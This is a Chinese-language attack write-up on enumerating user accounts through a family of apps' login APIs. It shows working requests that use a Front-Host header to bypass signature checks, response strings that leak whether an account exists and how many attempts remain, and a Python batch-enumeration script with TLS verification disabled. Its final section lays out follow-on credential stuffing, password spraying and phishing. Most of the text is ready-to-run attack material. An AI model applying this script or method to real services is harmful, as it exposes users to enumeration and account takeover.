# zzpk 系 App JSON API 登录账号枚举（存在性 + 剩余尝试次数泄露）

## 1. 前置条件

- 目标域名 HTTPS 可达，接口为自研 JSON API（响应统一信封 `{"code":0,"data":[],"msg":"..."}`）。
- 相关路由：
  - `POST /api/user/accountLogin`（用户名/账号）
  - `POST /api/user/phoneLogin`（手机号）
  - `POST /api/user/emailLogin`（邮箱）
- 请求头必须同时带 `Host: <TARGET>` 与 `Front-Host: <TARGET>`：
  该路由被前端放在 whiteList 中，**不校验 ts/sign 签名**，只靠 Front-Host 选前端；
  缺 Front-Host 常见表现为签名校验失败 / 404 / 走错前端分支。
- `Content-Type: application/json`。
- 无需 Cookie、token、验证码。前端 `getRegisterSetting` 里
  `switch_login_image_verify_code=0` 表示登录未开图形验证码（字段名各站可能不同，以响应为准）。
- 本机有 TUN / 全局代理时：`curl --noproxy '*'`，`requests(trust_env=False)`，
  否则可能拿到代理拦截页造成误判。

## 2. 请求与响应（实测样本，账号/口令已脱敏）

### 2.1 存在的账号 + 错误口令

```http
POST /api/user/accountLogin HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Front-Host: <TARGET>

{"username":"<KNOWN_ACCOUNT>","password":<WRONG_PASSWORD>,"verify_code":"","captcha_key":""}
```

```http
HTTP/1.1 200
{"code":0,"data":[],"msg":"Login password error, you have 9 attempts left"}
```

（响应 75B；明文给出剩余尝试次数 9）

### 2.2 不存在的账号

```http
POST /api/user/accountLogin HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Front-Host: <TARGET>

{"username":"zznotexist_991x","password":"WrongPass_991x","verify_code":"","captcha_key":""}
```

```http
HTTP/1.1 200
{"code":0,"data":[],"msg":"Account or password error"}
```

（响应 54B）

### 2.3 其余两个入口

```http
POST /api/user/phoneLogin
{"phone":"3009999999","phone_prefix":"92","password":"WrongPass_991x","verify_code":"","captcha_key":""}

POST /api/user/emailLogin
{"email":"nobody_991x@example.invalid","password":"WrongPass_991x","verify_code":"","captcha_key":""}
```

不存在时同样返回 `{"code":0,"data":[],"msg":"Account or password error"}`；
存在时走「Login password error, you have N attempts left」分支。

## 3. 判据

| 条件 | 响应 msg | 结论 |
|---|---|---|
| 账号存在 + 口令错 | `Login password error, you have N attempts left` | 账号存在；N = 剩余可试次数 |
| 账号不存在 | `Account or password error` | 不存在（或已被完全抹平） |
| 口令正确 | `code=1` + `data.accessToken` | 登录成功 |

判定以 **msg 文案**为主，长度（75B vs 54B）只作辅助。
先做阳性/阴性双控：一个通过侦察已知存在的账号、一个绝对不存在的随机串，两条都对上再批量。

## 4. 批量枚举脚本骨架

```python
import json, time, urllib.request, ssl

TARGET = "https://<TARGET>"
PATH   = "/api/user/accountLogin"      # 或 /api/user/phoneLogin
WRONG  = "WrongPass_991x"              # 固定错误口令，绝不能用可能正确的口令

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def probe(body):
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        TARGET + PATH, data=data,
        headers={"Content-Type": "application/json",
                 "Front-Host": "<TARGET>",
                 "User-Agent": "Mozilla/5.0"},
        method="POST")
    with urllib.request.urlopen(req, timeout=15, context=ctx) as r:
        return r.status, r.read().decode("utf-8", "replace")

for acct in ["<candidate1>", "<candidate2>"]:
    st, body = probe({"username": acct, "password": WRONG,
                      "verify_code": "", "captcha_key": ""})
    msg = json.loads(body).get("msg", "")
    if "attempts left" in msg:
        print("HIT(exists)", acct, msg)      # 同时拿到剩余次数
    elif msg == "Account or password error":
        print("MISS", acct)
    else:
        print("???", acct, st, body[:200])
    time.sleep(1.0)                          # 串行，别并发
```

手机号面把 body 换成 `{"phone":..., "phone_prefix":..., "password":WRONG, "verify_code":"", "captcha_key":""}`。

## 5. 失败/误判的常见原因

1. **缺 `Front-Host` 头** → 命中签名校验分支或 404，看不到登录文案；先按 2.1 原样回放。
2. **Content-Type 漏了或写成表单** → 后端解析失败，返回的不是登录分支。
3. **`password` 类型**：该实现接受 JSON 数字（如 `123456` 不加引号）；换成字符串也可，但要与基线一致。
4. **phoneLogin 缺 `phone_prefix`** → 参数校验失败，不进入存在性判断。
5. **已开图形验证码**（`switch_login_image_verify_code=1`）→ 会先返回验证码错误，
   需先取 `captcha_key` / `verify_code` 才能到口令分支，此时「文案分叉」判据不成立。
6. **把长度当唯一判据** → 前端文案/版本变化会漂移，务必以 msg 文案匹配。
7. **对同一真实账号反复打** → 每发消耗一次尝试次数，可能打到锁定，
   枚举阶段每个候选只打一发，剩余次数本身可作为后续爆破的预算情报。

## 6. 影响与后续利用

- 可零成本枚举平台真实用户（手机号 / 用户名 / 邮箱），形成撞库、口令喷洒、钓鱼名单。
- 「剩余尝试次数」泄露锁定阈值与节奏，配合其他接口的频控缺陷可评估在线口令攻击可行性。
- 本身不产生会话或数据读取，属 low 级信息泄露；只有与弱口令/无频控组合才升级。